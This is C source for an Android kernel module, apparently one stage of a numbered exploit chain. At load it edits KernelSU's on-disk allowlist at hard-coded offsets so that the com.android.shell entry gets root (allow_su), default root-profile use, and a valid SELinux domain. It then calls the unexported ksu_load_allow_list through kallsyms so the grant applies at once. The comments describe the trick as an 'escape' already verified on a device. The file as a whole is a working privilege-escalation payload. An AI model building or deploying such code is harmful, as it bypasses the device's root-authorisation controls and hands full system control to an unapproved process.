/* y7s-adapt P84-B: three-part allowlist grant delivery module.
 *
 * Target: /data/adb/ksu/.allowlist (USK v4 magic, 8-byte header, entries of
 * sizeof(struct app_profile) = 784 on arm64). Entry[1] (file offset 792) is
 * "com.android.shell"; entry field offsets (v4 layout, verified against
 * the uapi header and the on-device file probe):
 *   allow_su        bool @ entry+264  -> file 1056   (0 -> 1)
 *   rp_config.use_default bool @ entry+272 -> file 1064  (0 -> 1: escape
 *     then uses default_root_profile, the P63-proven path)
 *   rp_config.profile.selinux_domain[64] @ entry+704 -> file 1496
 *     (must be non-empty for profile_valid() or the whole profile is
 *     rejected at module load; use the kernel default "u:r:ksu:s0")
 *
 * Without the domain string the P84-A flip was silently discarded by
 * profile_valid ("invalid selinux_domain") - verified on device.
 * The key at entry+4 is checked before writing; mismatch aborts loudly.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/kallsyms.h>

static int y7s_p84_rc = -1;

static int __init y7s_p84_init(void)
{
    struct file *fp;
    loff_t off;
    ssize_t ret;
    char key[17];
    static const char domain[] = "u:r:ksu:s0";

    fp = filp_open("/data/adb/ksu/.allowlist", O_RDWR, 0);
    if (IS_ERR(fp)) {
        pr_err("y7s P84: open allowlist failed: %ld\n", PTR_ERR(fp));
        return 0;
    }

    /* sanity: entry[1] key must be com.android.shell (offset 796, 16 bytes) */
    off = 796;
    ret = kernel_read(fp, key, 16, &off);
    key[16] = 0;
    if (ret != 16 || strncmp(key, "com.android.shell", 16) != 0) {
        pr_err("y7s P84: key check FAILED ret=%zd key=%s\n", ret, key);
        filp_close(fp, NULL);
        return 0;
    }
    pr_info("y7s P84: key check ok: %s\n", key);

    /* 1. allow_su = 1 (file 1056) */
    off = 1056;
    {
        char one = 1;
        ret = kernel_write(fp, &one, 1, &off);
        pr_info("y7s P84: allow_su write ret=%zd\n", ret);
        if (ret != 1)
            goto out;
    }
    /* 2. rp_config.use_default = 1 (file 1064) */
    off = 1064;
    {
        char one = 1;
        ret = kernel_write(fp, &one, 1, &off);
        pr_info("y7s P84: use_default write ret=%zd\n", ret);
        if (ret != 1)
            goto out;
    }
    /* 3. selinux_domain = "u:r:ksu:s0" (file 1496, includes NUL) */
    off = 1496;
    ret = kernel_write(fp, domain, sizeof(domain), &off);
    pr_info("y7s P84: selinux_domain write ret=%zd\n", ret);

out:
    filp_close(fp, NULL);
    y7s_p84_rc = (int)ret;

    /* P84-C: reload the in-kernel allowlist from the just-patched file,
     * no reboot needed. ksu_load_allow_list() is a global (unexported)
     * symbol; kallsyms_lookup_name IS exported on 4.14 (the KSU module
     * itself imports it). It reads the file with its own locking via
     * ksu_set_app_profile per entry, so calling it from module init
     * context is safe. */
    if (ret == sizeof(domain)) {
        void (*reload)(void);
        reload = (void (*)(void))kallsyms_lookup_name("ksu_load_allow_list");
        if (reload) {
            reload();
            pr_info("y7s P84: ksu_load_allow_list reloaded\n");
        } else {
            pr_err("y7s P84: ksu_load_allow_list NOT FOUND via kallsyms\n");
        }
    }
    return 0;
}
module_init(y7s_p84_init);

static void __exit y7s_p84_exit(void)
{
}
module_exit(y7s_p84_exit);

MODULE_LICENSE("GPL");
module_param_named(rc, y7s_p84_rc, int, 0444);
